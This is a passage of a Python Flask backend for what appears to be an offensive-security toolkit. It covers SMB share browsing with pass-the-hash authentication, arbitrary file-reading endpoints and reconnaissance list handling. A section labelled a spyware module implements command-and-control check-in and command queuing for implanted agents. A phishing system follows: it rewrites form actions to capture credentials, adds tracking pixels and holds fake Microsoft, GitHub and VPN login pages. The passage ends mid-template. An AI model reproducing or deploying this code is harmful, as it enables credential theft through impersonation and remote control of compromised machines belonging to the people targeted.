        'tmp_writable':     os.access('/tmp', os.W_OK) if os.path.isdir('/tmp') else False,
        'disk_free_gb':     free_gb,
        'bind':             os.environ.get('X9_BIND', '127.0.0.1'),
    })


_ADB_DL_DIR = '/tmp/404x9-adbrowser'
try:
    _ADB_FILE_TTL_SECONDS = int(os.environ.get('X9_ADB_FILE_TTL_SECONDS', '3600'))
except (TypeError, ValueError):
    _ADB_FILE_TTL_SECONDS = 3600
_ADB_CLEANUP_INTERVAL_SECONDS = 300
_adb_last_cleanup = 0

def _adb_err(msg, status_code=400, **extra):
    payload = {'ok': False, 'error': msg}
    payload.update(extra)
    return jsonify(payload), status_code

def _adb_cleanup_staged_files(force=False):
    global _adb_last_cleanup
    now = time.time()
    if not force and now - _adb_last_cleanup < _ADB_CLEANUP_INTERVAL_SECONDS:
        return {'files': 0, 'dirs': 0}
    _adb_last_cleanup = now
    removed = {'files': 0, 'dirs': 0}
    if _ADB_FILE_TTL_SECONDS <= 0 or not os.path.isdir(_ADB_DL_DIR):
        return removed
    cutoff = now - _ADB_FILE_TTL_SECONDS
    for root, dirs, files in os.walk(_ADB_DL_DIR, topdown=False):
        for name in files:
            path = os.path.join(root, name)
            try:
                if os.path.getmtime(path) < cutoff:
                    os.remove(path)
                    removed['files'] += 1
            except OSError:
                pass
        for name in dirs:
            path = os.path.join(root, name)
            try:
                if not os.listdir(path) and os.path.getmtime(path) < cutoff:
                    os.rmdir(path)
                    removed['dirs'] += 1
            except OSError:
                pass
    return removed

def _adb_clean_target(v):
    v = str(v or '').strip().replace('\\', '/').strip('/')
    if not v or any(c in v for c in [';', '\n', '\r', '|', '&', '`', '$']):
        return ''
    return v

def _adb_clean_share(v):
    v = str(v or '').strip().strip('/\\')
    if not v or any(c in v for c in [';', '\n', '\r', '|', '&', '`', '$', '/', '\\']):
        return ''
    return v

def _adb_clean_remote_path(v, allow_empty=True):
    v = str(v or '').strip().replace('/', '\\').strip('\\')
    if not v and allow_empty:
        return ''
    if any(c in v for c in [';', '\n', '\r', '|', '&', '`', '$', '"']):
        return None
    parts = [x for x in v.split('\\') if x and x not in ['.', '..']]
    return '\\'.join(parts)

def _adb_auth_args(data):
    mode = (data.get('auth_mode') or 'password').strip().lower()
    domain = (data.get('domain') or '').strip()
    user = (data.get('username') or '').strip()
    password = data.get('password') or ''
    nt_hash = (data.get('hash') or '').strip()
    args = []
    if domain:
        args += ['-W', domain]
    if mode == 'null':
        args += ['-N']
    elif mode in ('kerberos', 'kcache'):
        args += ['--use-kerberos=required']
        if user:
            args += ['-U', user]
    elif mode == 'hash':
        secret = nt_hash or password
        if not user or not secret:
            return None, 'Falta usuario o NTLM hash.'
        if ':' in secret:
            secret = secret.split(':')[-1]
        args += ['-U', f'{user}%{secret}', '--pw-nt-hash']
    else:
        if not user:
            return None, 'Falta usuario.'
        args += ['-U', f'{user}%{password}']
    return args, ''

def _adb_run_smbclient(data, extra_args, timeout=25):
    target = _adb_clean_target(data.get('target'))
    if not target:
        return None, 'Target inválido.'
    auth, err = _adb_auth_args(data)
    if err:
        return None, err
    argv = ['smbclient'] + auth + extra_args
    try:
        r = subprocess.run(argv, capture_output=True, text=True, timeout=timeout, env=os.environ.copy())
        return r, ''
    except FileNotFoundError:
        return None, 'smbclient no está instalado.'
    except subprocess.TimeoutExpired:
        return None, 'Timeout ejecutando smbclient.'


def _adb_parse_shares(raw):
    shares = []
    for line in (raw or '').splitlines():
        line = line.rstrip()
        if not line.strip():
            continue
        if '|' in line:
            parts = line.split('|')
            if len(parts) >= 2 and parts[0] in ('Disk', 'IPC', 'Printer'):
                shares.append({'name': parts[1].strip(), 'type': parts[0].strip(), 'comment': '|'.join(parts[2:]).strip()})
                continue
        m = re.match(r'^\s*(\S+)\s+(Disk|IPC|Printer)\s*(.*)$', line, re.I)
        if m and m.group(1).lower() not in ('sharename', '---------'):
            shares.append({'name': m.group(1), 'type': m.group(2), 'comment': m.group(3).strip()})
    seen = set()
    out = []
    for sh in shares:
        key = sh['name'].lower()
        if key in seen:
            continue
        seen.add(key)
        out.append(sh)
    return out



def _adb_list_entries(data, target, share, remote_path, timeout=25):
    cmd = 'ls' if not remote_path else f'cd "{remote_path}"; ls'
    r, err = _adb_run_smbclient(data, [f'//{target}/{share}', '-c', cmd], timeout=timeout)
    if err:
        return [], err, ''
    raw = (r.stdout or '') + (r.stderr or '')
    return _adb_parse_ls(raw), '', raw

def _adb_parse_ls(raw):
    entries = []
    for line in (raw or '').splitlines():
        if not line.startswith('  ') and not line.startswith('\t'):
            continue
        t = line.strip()
        if not t or t.startswith('.') or 'blocks of size' in t.lower():
            continue
        m = re.match(r'^(.+?)\s+([ADHRS]+)\s+(\d+)\s+((?:Mon|Tue|Wed|Thu|Fri|Sat|Sun)\s+.+)$', t, re.I)
        if not m:
            continue
        name = m.group(1).rstrip()
        if name in ('.', '..'):
            continue
        attr = m.group(2)
        entries.append({
            'name': name,
            'is_dir': 'D' in attr,
            'size': int(m.group(3)),
            'attr': attr,
            'modified': m.group(4).strip(),
            'raw': t,
        })
    entries.sort(key=lambda x: (not x['is_dir'], x['name'].lower()))
    return entries

@app.route('/api/adbrowser/shares', methods=['POST'])
def api_adbrowser_shares():
    data = request.json or {}
    target = _adb_clean_target(data.get('target'))
    if not target:
        return _adb_err('Target inválido.')
    r, err = _adb_run_smbclient(data, ['-g', '-L', f'//{target}'], timeout=25)
    if err:
        return _adb_err(err, 500)
    raw = (r.stdout or '') + (r.stderr or '')
    shares = _adb_parse_shares(raw)
    return jsonify({'ok': r.returncode == 0 or bool(shares), 'shares': shares, 'raw': raw, 'code': r.returncode})

@app.route('/api/adbrowser/list', methods=['POST'])
def api_adbrowser_list():
    data = request.json or {}
    target = _adb_clean_target(data.get('target'))
    share = _adb_clean_share(data.get('share'))
    remote_path = _adb_clean_remote_path(data.get('path'), allow_empty=True)
    if not target or not share:
        return _adb_err('Target/share inválido.')
    if remote_path is None:
        return _adb_err('Ruta remota inválida.')
    entries, err, raw = _adb_list_entries(data, target, share, remote_path, timeout=25)
    if err:
        return _adb_err(err, 500)
    return jsonify({'ok': bool(entries) or 'NT_STATUS' not in raw, 'entries': entries, 'path': remote_path, 'raw': raw, 'code': 0 if entries else -1})

def _adb_stage_file(data):
    target = _adb_clean_target(data.get('target'))
    share = _adb_clean_share(data.get('share'))
    remote_path = _adb_clean_remote_path(data.get('path'), allow_empty=True)
    name = _adb_clean_remote_path(data.get('name'), allow_empty=False)
    if not target or not share or remote_path is None or not name or '\\' in name:
        return None, {'msg': 'Parámetros inválidos.', 'status_code': 400}
    _adb_cleanup_staged_files()
    os.makedirs(_ADB_DL_DIR, exist_ok=True)
    token = uuid.uuid4().hex
    safe_name = os.path.basename(name).replace('/', '_').replace('\\', '_')
    local = os.path.join(_ADB_DL_DIR, token + '_' + safe_name)
    candidates = [name]
    entries, list_err, list_raw = _adb_list_entries(data, target, share, remote_path, timeout=25)
    if list_raw:
        # If smbclient displayed a shortened long filename, prefer exact candidates from a fresh listing.
        norm = name.lower().rstrip('.')
        for ent in entries:
            en = ent.get('name', '')
            if ent.get('is_dir'):
                continue
            low = en.lower()
            if low == norm or low.startswith(norm) or norm.startswith(low):
                if en not in candidates:
                    candidates.append(en)
    cmds = []
    for cand in candidates:
        if remote_path:
            full_remote = remote_path + '\\' + cand
            cmds.append(f'cd "{remote_path}"; get "{cand}" "{local}"')
            cmds.append(f'get "{full_remote}" "{local}"')
        else:
            cmds.append(f'get "{cand}" "{local}"')
    raw_parts = []
    if list_err:
        raw_parts.append('[list warning] ' + list_err)
    elif list_raw:
        raw_parts.append('[fresh listing]\n' + list_raw)
    last_code = -1
    for cmd in cmds:
        r, err = _adb_run_smbclient(data, [f'//{target}/{share}', '-c', cmd], timeout=120)
        if err:
            return None, {'msg': err, 'status_code': 500}
        raw = (r.stdout or '') + (r.stderr or '')
        raw_parts.append('$ smbclient -c ' + cmd + '\n' + raw)
        last_code = r.returncode
        if r.returncode == 0 and os.path.isfile(local):
            return {'ok': True, 'name': safe_name, 'path': local, 'size': os.path.getsize(local), 'url': '/api/adbrowser/local-download/' + os.path.basename(local), 'raw': '\n'.join(raw_parts)}, None

    prefix_dir = os.path.join(_ADB_DL_DIR, token + '_mget')
    os.makedirs(prefix_dir, exist_ok=True)
    pattern = name.rstrip('.') + '*'
    mget_cmd = f'lcd "{prefix_dir}"; prompt off; mget "{pattern}"' if not remote_path else f'lcd "{prefix_dir}"; cd "{remote_path}"; prompt off; mget "{pattern}"'
    r, err = _adb_run_smbclient(data, [f'//{target}/{share}', '-c', mget_cmd], timeout=120)
    if err:
        return None, {'msg': err, 'status_code': 500}
    raw = (r.stdout or '') + (r.stderr or '')
    raw_parts.append('$ smbclient -c ' + mget_cmd + '\n' + raw)
    last_code = r.returncode
    try:
        matches = [os.path.join(prefix_dir, x) for x in os.listdir(prefix_dir) if os.path.isfile(os.path.join(prefix_dir, x))]
    except OSError:
        matches = []
    if len(matches) == 1:
        real_name = os.path.basename(matches[0])
        final = os.path.join(_ADB_DL_DIR, token + '_' + real_name)
        os.replace(matches[0], final)
        return {'ok': True, 'name': real_name, 'path': final, 'size': os.path.getsize(final), 'url': '/api/adbrowser/local-download/' + os.path.basename(final), 'raw': '\n'.join(raw_parts), 'matched_by': 'mget-prefix'}, None
    if len(matches) > 1:
        return None, {'msg': 'El prefijo coincide con varios archivos; entra a una carpeta mas especifica o usa un nombre mas exacto.', 'status_code': 409, 'raw': '\n'.join(raw_parts), 'matches': [os.path.basename(x) for x in matches[:20]], 'remote_path': remote_path, 'name': name}
    return None, {'msg': 'No se pudo descargar el archivo.', 'status_code': 500, 'raw': '\n'.join(raw_parts), 'code': last_code, 'remote_path': remote_path, 'name': name}

def _adb_exiftool_summary(path):
    try:
        r = subprocess.run(['exiftool', '-j', '-a', '-u', '-G1', path], capture_output=True, text=True, timeout=30)
    except FileNotFoundError:
        return None, 'exiftool no está instalado.'
    except subprocess.TimeoutExpired:
        return None, 'Timeout ejecutando exiftool.'
    raw = (r.stdout or '') + (r.stderr or '')
    if r.returncode != 0 and not r.stdout:
        return None, raw.strip() or 'Exiftool no pudo leer metadata.'
    try:
        parsed = json.loads(r.stdout or '[]')
        meta = parsed[0] if parsed else {}
    except Exception:
        return None, raw.strip() or 'Exiftool devolvió JSON inválido.'

    def pick(*names):
        wanted = {n.lower() for n in names}
        for key, val in meta.items():
            tail = key.split(':')[-1].lower()
            if tail in wanted and val not in (None, ''):
                return str(val)
        return ''

    summary = {
        'creator': pick('Creator', 'Author', 'CreatorTool', 'LastModifiedBy', 'OwnerName'),
        'author': pick('Author'),
        'last_modified_by': pick('LastModifiedBy'),
        'company': pick('Company'),
        'producer': pick('Producer'),
        'software': pick('Software', 'Application', 'CreatorTool', 'WritingApp'),
        'title': pick('Title'),
        'subject': pick('Subject'),
        'created': pick('CreateDate', 'DateCreated', 'CreationDate'),
        'modified': pick('ModifyDate', 'DateModified', 'ModDate'),
        'file_type': pick('FileType', 'MIMEType'),
        'pages': pick('PageCount', 'Pages'),
    }
    fields = []
    preferred = ['Creator', 'Author', 'LastModifiedBy', 'Company', 'Producer', 'Software', 'Application', 'CreatorTool', 'WritingApp', 'Title', 'Subject', 'CreateDate', 'ModifyDate', 'FileType', 'MIMEType', 'PageCount', 'Pages']
    preferred_lc = {x.lower() for x in preferred}
    for key, val in meta.items():
        tail = key.split(':')[-1]
        if tail.lower() in preferred_lc and val not in (None, ''):
            fields.append({'key': tail, 'group': key.rsplit(':', 1)[0] if ':' in key else '', 'value': str(val)})
    seen = set()
    deduped = []
    for item in fields:
        sig = (item['key'].lower(), item['value'])
        if sig in seen:
            continue
        seen.add(sig)
        deduped.append(item)
    return {'summary': summary, 'fields': deduped[:40], 'raw': raw, 'code': r.returncode}, ''

@app.route('/api/adbrowser/download', methods=['POST'])
def api_adbrowser_download():
    result, err = _adb_stage_file(request.json or {})
    if err:
        return _adb_err(err.pop('msg'), err.pop('status_code', 400), **err)
    return jsonify(result)

@app.route('/api/adbrowser/metadata', methods=['POST'])
def api_adbrowser_metadata():
    result, err = _adb_stage_file(request.json or {})
    if err:
        return _adb_err(err.pop('msg'), err.pop('status_code', 400), **err)
    meta, meta_err = _adb_exiftool_summary(result['path'])
    if meta_err:
        return _adb_err(meta_err, 500, file=result, raw=result.get('raw', ''))
    return jsonify({'ok': True, 'file': result, 'metadata': meta})

@app.route('/api/adbrowser/local-download/<name>')
def api_adbrowser_local_download(name):
    from flask import send_file
    if '/' in name or '\\' in name or '..' in name:
        return 'Invalid file', 400
    _adb_cleanup_staged_files()
    path = os.path.join(_ADB_DL_DIR, name)
    if not os.path.isfile(path):
        return 'Not found', 404
    display = name.split('_', 1)[1] if '_' in name else name
    inline = request.args.get('inline') == '1'
    return send_file(path, as_attachment=not inline, download_name=display)

@app.route('/api/files/list')
def api_files_list():
    dirs = ['/tmp', os.path.expanduser('~'), '/root']
    result = {}
    for d in dirs:
        if not os.path.isdir(d):
            continue
        try:
            files = []
            for f in sorted(os.listdir(d)):
                fp   = os.path.join(d, f)
                stat = os.stat(fp)
                files.append({'name': f, 'path': fp, 'size': stat.st_size,
                               'is_dir': os.path.isdir(fp)})
            result[d] = files
        except PermissionError:
            result[d] = []
    return jsonify(result)

@app.route('/api/files/browse')
def api_files_browse():
    path = request.args.get('path', '/usr/share/wordlists')
    if not os.path.isdir(path):
        return jsonify({'error': 'No es un directorio'}), 400
    try:
        entries = []
        for name in sorted(os.listdir(path)):
            fp = os.path.join(path, name)
            try:
                st = os.stat(fp)
                entries.append({
                    'name': name,
                    'path': fp,
                    'is_dir': os.path.isdir(fp),
                    'size': st.st_size
                })
            except OSError:
                pass
        return jsonify({'path': path, 'entries': entries})
    except PermissionError:
        return jsonify({'error': 'Permiso denegado'}), 403

@app.route('/api/files/read')
def api_files_read():
    path = request.args.get('path', '')
    if not path or not os.path.isfile(path):
        return jsonify({'error': 'Archivo no encontrado'}), 404
    try:
        with open(path, 'r', errors='replace') as f:
            content = f.read(500_000)
        return jsonify({'path': path, 'content': content})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/httpx/init', methods=['POST'])
def api_httpx_init():
    path    = (request.json or {}).get('path', '/tmp/httpx.txt')
    out_dir = os.path.dirname(os.path.abspath(path)) or '/tmp'
    for name in ('httpx-live.txt', 'httpx-200.txt', 'httpx-403.txt', 'httpx-30x.txt'):
        open(os.path.join(out_dir, name), 'w').close()
    return jsonify({'ok': True, 'dir': out_dir})

@app.route('/api/httpx/append', methods=['POST'])
def api_httpx_append():
    data    = request.json or {}
    out_dir = data.get('dir', '/tmp')
    mapping = {
        'httpx-live.txt': data.get('live',      []),
        'httpx-200.txt':  data.get('ok',        []),
        'httpx-403.txt':  data.get('forbidden', []),
        'httpx-30x.txt':  data.get('redirects', []),
    }
    for name, urls in mapping.items():
        if not urls:
            continue
        fpath = os.path.join(out_dir, name)
        try:
            with open(fpath, 'r', errors='replace') as f:
                existing = {l.strip() for l in f if l.strip()}
        except FileNotFoundError:
            existing = set()
        new_urls = [u for u in urls if u not in existing]
        if new_urls:
            with open(fpath, 'a') as f:
                f.write('\n'.join(new_urls) + '\n')
    return jsonify({'ok': True})

@app.route('/api/httpx/parse', methods=['POST'])
def api_httpx_parse():
    path = (request.json or {}).get('path', '/tmp/httpx.txt')
    if not os.path.isfile(path):
        return jsonify({'error': 'Archivo no encontrado: ' + path}), 404
    try:
        with open(path, 'r', errors='replace') as f:
            lines = [l.strip() for l in f if l.strip()]

        ok, forbidden, redirects, other = [], [], [], []
        seen = set()
        for line in lines:
            m = re.match(r'^(https?://\S+)', line)
            if not m:
                continue
            url = m.group(1).rstrip(',;)]')
            if url in seen:
                continue
            seen.add(url)
            # Extract HTTP status codes from any bracket group. httpx emits
            # [200], [301,302,200], and often other metadata groups nearby.
            codes = []
            for group in re.findall(r'\[([^\[\]]+)\]', line):
                codes.extend(int(c) for c in re.findall(r'\b\d{3}\b', group))
            if not codes:
                continue
            has_3xx = any(300 <= c < 400 for c in codes)
            last = codes[-1]
            if has_3xx:
                redirects.append(url)
            elif 200 <= last < 300:
                ok.append(url)
            elif last == 403:
                forbidden.append(url)
            elif last > 0:
                other.append(url)

        all_live = ok + forbidden + redirects + other
        out_dir  = os.path.dirname(path)

        files = {
            os.path.join(out_dir, 'httpx-live.txt'): all_live,
            os.path.join(out_dir, 'httpx-200.txt'):  ok,
            os.path.join(out_dir, 'httpx-403.txt'):  forbidden,
            os.path.join(out_dir, 'httpx-30x.txt'):  redirects,
        }
        for fpath, urls in files.items():
            with open(fpath, 'w') as f:
                f.write('\n'.join(urls) + ('\n' if urls else ''))

        return jsonify({
            'ok':    True,
            'total': len(all_live),
            'counts': {'200': len(ok), '403': len(forbidden),
                       '30x': len(redirects), 'other': len(other)},
            'files': {
                'live': os.path.join(out_dir, 'httpx-live.txt'),
                '200':  os.path.join(out_dir, 'httpx-200.txt'),
                '403':  os.path.join(out_dir, 'httpx-403.txt'),
                '30x':  os.path.join(out_dir, 'httpx-30x.txt'),
            },
            'samples': {'200': ok[:3], '403': forbidden[:3], '30x': redirects[:3]},
        })
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/subs/save', methods=['POST'])
def api_subs_save():
    data = request.json or {}
    raw  = data.get('text', '')
    path = data.get('path', '/tmp/subs.txt')
    lines = [l.strip() for l in raw.splitlines()]
    lines = [l for l in lines if l and not l.startswith('#')]
    seen = set(); deduped = []
    for l in lines:
        if l not in seen:
            seen.add(l); deduped.append(l)
    try:
        with open(path, 'w') as f:
            f.write('\n'.join(deduped) + ('\n' if deduped else ''))
        return jsonify({'ok': True, 'count': len(deduped), 'path': path})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/subs/load', methods=['POST'])
def api_subs_load():
    path = (request.json or {}).get('path', '')
    if not path or not os.path.isfile(path):
        return jsonify({'error': 'Archivo no encontrado'}), 404
    try:
        with open(path, 'r', errors='replace') as f:
            content = f.read(2_000_000)
        lines = [l.strip() for l in content.splitlines() if l.strip() and not l.startswith('#')]
        seen = set(); deduped = []
        for l in lines:
            if l not in seen:
                seen.add(l); deduped.append(l)
        return jsonify({'ok': True, 'count': len(deduped), 'lines': deduped})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/interfaces')
def api_interfaces():
    try:
        r = subprocess.run(['ip', '-o', 'link', 'show'],
                           capture_output=True, text=True, timeout=5)
        ifaces = re.findall(r'^\d+:\s+(\S+):', r.stdout, re.MULTILINE)
        ifaces = [i.rstrip(':') for i in ifaces if i not in ('lo',)]
        return jsonify({'interfaces': ifaces})
    except Exception as e:
        return jsonify({'interfaces': ['eth0', 'wlan0'], 'error': str(e)})

# ═══════════════════════════════════════════════════════════════════════════════
# ── SPYWARE MODULE — C2 + Phishing ──────────────────────────────────────────
# ═══════════════════════════════════════════════════════════════════════════════

# ── C2 Session Store ──────────────────────────────────────────────────────────
c2_sessions = {}   # session_id -> session dict
c2_lock     = threading.Lock()

@app.route('/api/c2/checkin', methods=['POST'])
def c2_checkin():
    """Agent HTTP check-in. Returns next queued command (if any)."""
    data    = request.json or {}
    sid     = data.get('id') or uuid.uuid4().hex[:8]
    now_str = datetime.datetime.now().isoformat()
    with c2_lock:
        if sid not in c2_sessions:
            c2_sessions[sid] = {
                'id':         sid,
                'hostname':   data.get('hostname', 'unknown'),
                'ip':         request.remote_addr,
                'os':         data.get('os', 'unknown'),
                'user':       data.get('user', 'unknown'),
                'first_seen': now_str,
                'last_seen':  now_str,
                'cmd_queue':  [],
                'results':    [],
            }
        else:
            c2_sessions[sid]['last_seen'] = now_str
            c2_sessions[sid]['ip']        = request.remote_addr
        cmd = None
        if c2_sessions[sid]['cmd_queue']:
            cmd = c2_sessions[sid]['cmd_queue'].pop(0)
    return jsonify({'cmd': cmd, 'session_id': sid})

@app.route('/api/c2/result', methods=['POST'])
def c2_result():
    """Agent posts command output."""
    data = request.json or {}
    sid  = data.get('session_id', '')
    with c2_lock:
        if sid in c2_sessions:
            c2_sessions[sid]['results'].append({
                'cmd':    data.get('cmd', ''),
                'output': data.get('output', ''),
                'ts':     datetime.datetime.now().isoformat(),
            })
            # Keep only last 100 results per session
            c2_sessions[sid]['results'] = c2_sessions[sid]['results'][-100:]
    return jsonify({'ok': True})

@app.route('/api/c2/sessions')
def c2_sessions_api():
    """List all sessions with alive status."""
    now = datetime.datetime.now()
    with c2_lock:
        result = []
        for s in c2_sessions.values():
            ls    = datetime.datetime.fromisoformat(s['last_seen'])
            alive = (now - ls).total_seconds() < 90
            result.append({
                'id':          s['id'],
                'hostname':    s['hostname'],
                'ip':          s['ip'],
                'os':          s['os'],
                'user':        s['user'],
                'first_seen':  s['first_seen'],
                'last_seen':   s['last_seen'],
                'alive':       alive,
                'pending_cmds': len(s['cmd_queue']),
                'results':     s['results'],
            })
    return jsonify({'sessions': result})

@app.route('/api/c2/cmd/<session_id>', methods=['POST'])
def c2_send_cmd(session_id):
    """Queue a command for a session."""
    data = request.json or {}
    cmd  = data.get('cmd', '').strip()
    if not cmd:
        return jsonify({'error': 'No command'}), 400
    ok, reason = sanitize_cmd(cmd)
    if not ok:
        return jsonify({'error': reason}), 403
    with c2_lock:
        if session_id not in c2_sessions:
            return jsonify({'error': 'Session not found'}), 404
        c2_sessions[session_id]['cmd_queue'].append(cmd)
    return jsonify({'ok': True})

@app.route('/api/c2/kill/<session_id>', methods=['POST'])
def c2_kill_session(session_id):
    """Remove a session."""
    with c2_lock:
        c2_sessions.pop(session_id, None)
    return jsonify({'ok': True})

@app.route('/api/c2/clear_results/<session_id>', methods=['POST'])
def c2_clear_results(session_id):
    """Clear result history for a session."""
    with c2_lock:
        if session_id in c2_sessions:
            c2_sessions[session_id]['results'] = []
    return jsonify({'ok': True})

# ═══════════════════════════════════════════════════════════════════════════════
# ── PERSISTENCE ─────────────────────────────────────────────────────────────
# ═══════════════════════════════════════════════════════════════════════════════
_DATA_DIR  = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'data')
_DATA_FILE = os.path.join(_DATA_DIR, 'state.json')
os.makedirs(_DATA_DIR, exist_ok=True)
_save_lock = threading.Lock()


def _atomic_json_dump(path, obj):
    """Write JSON to a temp file and atomically replace the target."""
    tmp = path + '.tmp'
    with open(tmp, 'w', encoding='utf-8') as f:
        json.dump(obj, f, indent=2, default=str)
    os.replace(tmp, path)

# Telegram config declared here so _save_state can reference it
_tg_config = {'enabled': False, 'token': '', 'chat_id': ''}
_tg_lock   = threading.Lock()

def _load_state():
    """Load persisted state from data/state.json at startup."""
    if not os.path.isfile(_DATA_FILE):
        return {}
    try:
        with open(_DATA_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except Exception as e:
        print('[state] load error:', e)
        return {}

def _save_state():
    """Persist mutable state to data/state.json (called after every mutation)."""
    try:
        snapshot = {}
        with phish_lock:
            snapshot['phish_creds'] = list(phish_creds)
        with camp_lock:
            snapshot['campaigns'] = {k: v for k, v in campaigns.items()}
        with track_lock:
            snapshot['phish_tracking'] = dict(phish_tracking)
        with clone_lock:
            snapshot['cloned_sites'] = {k: {ck: cv for ck, cv in v.items() if ck != 'html'}
                                         for k, v in cloned_sites.items()}
        with deploy_lock:
            snapshot['deployed_pages'] = {k: {dk: dv for dk, dv in v.items() if dk != 'html'}
                                           for k, v in deployed_pages.items()}
        with _tg_lock:
            snapshot['tg_config'] = dict(_tg_config)
        with _save_lock:
            _atomic_json_dump(_DATA_FILE, snapshot)
    except Exception as e:
        print('[state] save error:', e)

# ═══════════════════════════════════════════════════════════════════════════════
# ── PHISHING CAMPAIGN SYSTEM ────────────────────────────────────────────────
# ═══════════════════════════════════════════════════════════════════════════════
phish_creds    = []
phish_lock     = threading.Lock()
campaigns      = {}          # cid  -> campaign dict
camp_lock      = threading.Lock()
phish_tracking = {}          # track_id -> tracking dict
track_lock     = threading.Lock()
cloned_sites   = {}          # clone_id -> {html, url, ...}
clone_lock     = threading.Lock()
deployed_pages = {}          # page_id  -> {html, name, active, created_at, hits}
deploy_lock    = threading.Lock()
_camp_logs     = []          # rolling log (max 500)
clog_lock      = threading.Lock()

PIXEL_GIF = (
    b'\x47\x49\x46\x38\x39\x61\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff'
    b'\x00\x00\x00\x21\xf9\x04\x00\x00\x00\x00\x00\x2c\x00\x00\x00\x00'
    b'\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00\x3b'
)

def _log_phish(msg, level='info'):
    entry = {'ts': datetime.datetime.now().isoformat(), 'msg': msg, 'level': level}
    with clog_lock:
        _camp_logs.append(entry)
        if len(_camp_logs) > 500:
            _camp_logs.pop(0)

def _build_landing(html, track_id, redirect_url):
    """Inject tracking pixel + override form actions in a phishing page."""
    import re as _re
    pixel   = ('<img src="/api/phish/px/' + track_id +
               '" width="1" height="1" style="position:absolute;opacity:0">')
    cap_url = '/api/phish/capture?track_id=' + track_id + '&redirect=' + redirect_url
    html    = _re.sub(r'action\s*=\s*"[^"]*"',
                      'action="' + cap_url + '"', html, flags=_re.IGNORECASE)
    html    = _re.sub(r'action\s*=\s*\'[^\']*\'',
                      "action='" + cap_url + "'", html, flags=_re.IGNORECASE)
    if '</form>' in html and 'action=' not in html:
        html = html.replace('</form>', ' action="' + cap_url + '"></form>', 1)
    html = html.replace('</body>', pixel + '</body>') if '</body>' in html else html + pixel
    return html

PHISH_TEMPLATES = {
    'generic': (
        '<!DOCTYPE html><html><head><title>Login</title>'
        '<style>*{box-sizing:border-box;margin:0;padding:0}'
        'body{font-family:Arial,sans-serif;background:#f0f2f5;display:flex;align-items:center;justify-content:center;min-height:100vh}'
        '.box{background:#fff;padding:30px;border-radius:8px;box-shadow:0 2px 12px rgba(0,0,0,.15);width:360px}'
        'h2{text-align:center;margin-bottom:20px;color:#333}'
        'input{width:100%;padding:10px;margin:6px 0 14px;border:1px solid #ddd;border-radius:4px;font-size:14px}'
        'button{width:100%;padding:11px;background:#1877f2;color:#fff;border:none;border-radius:4px;font-size:15px;cursor:pointer}'
        'button:hover{background:#166fe5}'
        'p{text-align:center;margin-top:14px;font-size:13px;color:#666}</style>'
        '</head><body><div class="box"><h2>Sign In</h2>'
        '<form method="POST" action="/api/phish/capture">'
        '<input name="username" placeholder="Email or Username" required>'
        '<input name="password" type="password" placeholder="Password" required>'
        '<button type="submit">Sign In</button></form>'
        '<p>Forgot password? <a href="#">Reset</a></p></div></body></html>'
    ),
    'office365': (
        '<!DOCTYPE html><html><head><title>Sign in - Microsoft</title>'
        '<meta name="viewport" content="width=device-width,initial-scale=1">'
        '<style>*{box-sizing:border-box;margin:0;padding:0}'
        'body{font-family:"Segoe UI",Tahoma,Geneva,Verdana,sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh}'
        '.wrap{width:440px;padding:44px 44px 30px;border:1px solid #ccc;border-radius:2px}'
        '.logo{font-size:22px;font-weight:600;color:#0078d4;margin-bottom:24px}'
        'h1{font-size:24px;font-weight:600;margin-bottom:16px;color:#1b1b1b}'
        'input{width:100%;padding:8px 0;margin-bottom:16px;border:none;border-bottom:1px solid #999;font-size:15px;outline:none;background:transparent}'
        'input:focus{border-bottom:2px solid #0078d4}'
        'button{width:100%;padding:10px;background:#0078d4;color:#fff;border:none;font-size:14px;cursor:pointer;margin-top:8px}'
        'button:hover{background:#106ebe}'
        '.foot{font-size:13px;color:#666;margin-top:16px}</style>'
        '</head><body><div class="wrap"><div class="logo">Microsoft</div><h1>Sign in</h1>'
        '<form method="POST" action="/api/phish/capture">'
        '<input name="username" placeholder="Email, phone, or Skype" required>'
        '<input name="password" type="password" placeholder="Password" required>'
        '<button type="submit">Sign in</button></form>'
        '<div class="foot">No account? <a href="#">Create one!</a></div></div></body></html>'
    ),
    'github': (
        '<!DOCTYPE html><html><head><title>Sign in to GitHub</title>'
        '<style>*{box-sizing:border-box;margin:0;padding:0}'
        'body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",sans-serif;background:#f6f8fa}'
        'header{background:#24292f;padding:16px;text-align:center}'
        'header span{color:#fff;font-size:24px;font-weight:700;letter-spacing:-1px}'
        '.wrap{max-width:340px;margin:40px auto}'
        '.box{background:#fff;border:1px solid #d0d7de;border-radius:6px;padding:20px;margin-bottom:16px}'
        'h1{font-size:24px;font-weight:300;text-align:center;margin-bottom:16px;color:#24292f}'
        'label{display:block;font-size:14px;font-weight:600;margin-bottom:4px;color:#24292f}'
        'input{width:100%;padding:7px 12px;margin-bottom:12px;border:1px solid #d0d7de;border-radius:6px;font-size:14px}'
        'button{width:100%;padding:8px;background:#2da44e;color:#fff;border:none;border-radius:6px;font-size:14px;cursor:pointer;font-weight:600}'
        'button:hover{background:#2c974b}</style>'
        '</head><body><header><span>GitHub</span></header><div class="wrap"><div class="box">'
        '<h1>Sign in to GitHub</h1>'
        '<form method="POST" action="/api/phish/capture">'
        '<label>Username or email address</label><input name="username" required>'
        '<label>Password</label><input name="password" type="password" required>'
        '<button type="submit">Sign in</button></form></div></div></body></html>'
    ),
    'vpn': (
        '<!DOCTYPE html><html><head><title>VPN Portal</title>'
        '<style>*{box-sizing:border-box;margin:0;padding:0}'
        'body{font-family:"Segoe UI",sans-serif;background:linear-gradient(135deg,#1a1a2e 0%,#16213e 50%,#0f3460 100%);min-height:100vh;display:flex;align-items:center;justify-content:center}'
        '.card{background:rgba(255,255,255,.05);backdrop-filter:blur(10px);border:1px solid rgba(255,255,255,.1);border-radius:12px;padding:40px;width:380px}'
        'h2{color:#fff;text-align:center;margin-bottom:8px;font-size:22px}'
        '.sub{color:rgba(255,255,255,.5);text-align:center;font-size:13px;margin-bottom:28px}'
